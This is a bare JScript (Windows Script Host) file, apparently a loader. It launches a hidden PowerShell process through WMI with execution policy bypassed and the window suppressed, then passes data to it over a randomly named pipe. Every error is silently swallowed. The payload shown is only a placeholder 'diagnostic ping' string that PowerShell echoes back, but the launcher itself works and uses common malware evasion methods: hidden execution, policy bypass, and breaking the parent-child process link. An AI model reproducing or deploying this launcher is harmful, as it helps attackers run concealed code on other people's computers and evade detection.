(function () {
try {
var text = "diagnostic ping";
var self = WScript.ScriptFullName;
text = text.split("\u0001J1SF\u0001").join(self.split("'").join("''"));
var pipeName = "n" + Math.floor(Math.random() * 900000 + 100000);
var reader = "$n='@@N@@';$p=New-Object IO.Pipes.NamedPipeServerStream($n,1,1,0,1073741824,1048576,1048576);$w=$p.BeginWaitForConnection($null,$null);if(-not $w.AsyncWaitHandle.WaitOne(180000)){$p.Close();return};$p.EndWaitForConnection($w);$r=New-Object IO.StreamReader($p,[Text.Encoding]::Default);$t=$r.ReadToEnd();$r.Dispose();$p.Dispose();if($t.Length -lt 100){return};Write-Output $t";
var sh = WScript.CreateObject("WScript.Shell");
var ps = sh.ExpandEnvironmentStrings("%SystemRoot%\\System32\\WindowsPowerShell\\v1.0\\powershell.exe");
var cmd = "\"" + ps + "\" -NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -Command \"" + reader.split("@@N@@").join(pipeName) + "\"";
var loc = WScript.CreateObject("WbemScripting.SWbemLocator");
var svc = loc.ConnectServer(null, "root\\cimv2");
var pc = svc.Get("Win32_Process");
var sui = svc.Get("Win32_ProcessStartup").SpawnInstance_();
sui.ShowWindow = 0;
var inp = pc.Methods_("Create").InParameters.SpawnInstance_();
inp.CommandLine = cmd;
inp.ProcessStartupInformation = sui;
svc.ExecMethod("Win32_Process", "Create", inp);
WScript.Sleep(1200 + 800);
var fs = WScript.CreateObject("Scripting.FileSystemObject");
var stream = fs.CreateTextFile("\\\\.\\pipe\\" + pipeName, true);
stream.Write(text);
stream.Close();
} catch (e) { }
})();
